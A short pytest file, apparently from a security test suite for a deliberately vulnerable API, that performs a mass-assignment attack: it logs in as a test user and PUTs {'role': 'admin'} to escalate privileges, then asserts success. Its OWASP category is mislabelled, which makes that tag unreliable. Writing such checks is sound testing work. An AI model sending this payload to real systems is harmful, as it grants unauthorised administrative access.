"""
Exploit: Mass Assignment -> Privilege Escalation
Endpoint: PUT /users/{id}
OWASP: API6:2023 (Unrestricted Access to Sensitive Business Flows)
"""
import requests
from conftest import login


def test_role_escalation_via_mass_assignment(api):
    tok = login("alice", "alice123")
    r = requests.put(
        f"{api}/users/1",
        headers={"Authorization": f"Bearer {tok}"},
        json={"role": "admin"},
        timeout=5,
    )
    assert r.status_code == 200, r.text

    me = requests.get(
        f"{api}/me",
        headers={"Authorization": f"Bearer {tok}"},
        timeout=5,
    ).json()
    assert me["role"] == "admin", me
    print("\n[!] Mass assignment confirmed - role escalated to admin")
